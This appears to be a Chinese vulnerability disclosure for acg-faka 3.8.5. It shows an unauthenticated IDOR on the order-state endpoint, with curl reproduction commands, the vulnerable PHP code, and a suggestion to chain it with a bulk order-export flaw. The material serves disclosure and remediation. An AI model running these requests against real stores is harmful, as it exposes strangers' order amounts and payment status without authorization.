# acg-faka 3.8.5 `POST /user/api/order/state`：零认证 + 无归属校验，凭 trade_no 读他人订单金额与状态

## 一句话结论

`state` action 只有一条 `where("trade_no", $tradeNo)`，全程没有 `user_id` / `owner` / `contact` 归属条件；类级拦截器只挂 `[Waf, UserVisitor]`（**不是登录墙**），`UserVisitor` 在无 Cookie 时直接 `return` 放行。结果：匿名者仅凭 18 位 trade_no 即可读出任意他人订单的 `id / amount / status`。

## 前置

- 无需账号 / Cookie / Authorization（响应也不下发会话）。
- 一个目标订单的 18 位 `trade_no`。它不是秘密：支付回跳 URL、前端订单查询页（`/user/index/query?tradeNo=`）、客服沟通、订单截图都含单号。
- `curl --noproxy '*'` 直连；串行 ≥4s；只做点值抽样，不做区间枚举。
- Host / Referer 指向同一 canonical 域（本接口挂 UserVisitor 而非 UserSession，实测不校验 Referer，保持同域只是避免与其它门混淆）。

## 复现（6 发，全部只读）

```bash
H='https://<acg-faka-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
PH=(-H "Referer: $H/" -H 'X-Requested-With: XMLHttpRequest'
    -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' -A "$UA")

# ① 基线：自己的单（证明接口匿名可达、确实回 amount+status）
curl -sS -k --noproxy '*' "${PH[@]}" -X POST "$H/user/api/order/state" \
  -d 'tradeNo=<自建单号>' -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 / 105B / {"code":200,"msg":"success","data":{"id":...,"trade_no":"...","amount":2.55,"status":0}}

# ② 核心：他人单（与 /user/api/index/query 侧已知值逐字段比对）
curl -sS -k --noproxy '*' "${PH[@]}" -X POST "$H/user/api/order/state" \
  -d 'tradeNo=<他人单号A>' -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 / 104B / {"code":200,...,"amount":133,"status":0}

# ③ 第二个他人单（排除单点偶然）
# 期望 200 / 105B / {"code":200,...,"amount":1300,"status":0}

# ④ 负数对照：不存在的单号
curl -sS -k --noproxy '*' "${PH[@]}" -X POST "$H/user/api/order/state" \
  -d 'tradeNo=888888888888888888' -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 / 43B / {"code":0,"msg":"未查询到相关信息"}

# ⑤ 参数名对照：下划线写法应落同一空分支
curl -sS -k --noproxy '*' "${PH[@]}" -X POST "$H/user/api/order/state" \
  -d 'trade_no=<他人单号A>' -w '\n[%{http_code} %{size_download}B]\n'
# 期望 200 / 43B / 同一 md5（服务端只认 tradeNo 驼峰）
```

## 源码判据（决定性）

```php
// app/Controller/User/Api/Order.php:30
#[Interceptor([Waf::class, UserVisitor::class])]      // 无 UserSession
// app/Controller/User/Api/Order.php:210-227
public function state(#[Post] string $tradeNo): array {
    if (Throttle::tooMany("state:ip:" . Client::getAddress(), 120, 600)) { ... }
    $order = \App\Model\Order::query()->where("trade_no", $tradeNo)
                ->first(['id','trade_no','amount','status']);
    if (!$order) { $order = UserRecharge::query()->where("trade_no", $tradeNo)
                ->first(['id','trade_no','amount','status']); }
    if (!$order) { throw new JSONException("未查询到相关信息"); }
    return $this->json(200,'success',$order->toArray());
}
// app/Interceptor/UserVisitor.php:24-41
if (!array_key_exists(User::SESSION, $_COOKIE)) { return; }   // 无 cookie 直接放行
```

唯一的 `where()` 条件就是 `trade_no` 本身，**没有 user_id / owner / contact**。

## 判据

- **成立**：无 Cookie 请求他人 trade_no 返回 `code:200` + `data.amount/status`，且与同站 `/user/api/index/query` 侧已知值**逐字段一致**（本实例 133 / 1300，status 均为 0）；重复投递逐字节相同。
- **排除兜底伪造**：不存在的单号落 43B `{"code":0,"msg":"未查询到相关信息"}`，与命中档（104/105B，含 data）长度与 md5 完全不同 ⇒ 存在性分支真实执行。
- **参数名严格**：`trade_no` 下划线写法落同一空分支（与不存在档逐字节同 md5）⇒ 服务端只认 `tradeNo`。
- **同一实现在 Order 查不到时回落查 `UserRecharge`** ⇒ 充值单的金额/状态同在此匿名读取面上。

## 定级与影响

medium：trade_no 为 18 位纯数字（熵约 59.5 bit），不可批量枚举，故不 critical；但它在业务上并非秘密，拿到即绕过登录读到下单金额与实时支付状态。与既有「`/user/api/index/query` 凭 contact 批量导出订单」类缺陷串联可放大：先取 trade_no 列表，再逐单取精确金额与支付状态，全程零账号。

## 失败/误判的常见原因

1. **带 Cookie 测**：会因会话上下文不同产生歧义；主判据必须**零 Cookie**。
2. **只看 HTTP 200**：必须比对 body 长度/md5 与是否存在 `data` 字段，防止把统一兜底页当命中。
3. **参数名写错就下"接口不存在"结论**：`trade_no`、`tradeNo`、`orderId` 返回的都是同一句「未查询到相关信息」，必须回源码确认参数名。
4. **走平台代理**：该域前置 CDN，走代理会改写响应 → 一律 `--noproxy '*'`。
5. **拿自建单当证据**：只读自己的单只证明"接口可达"，必须用**他人单**并与另一独立信道（query 侧）交叉比对才算 IDOR 成立。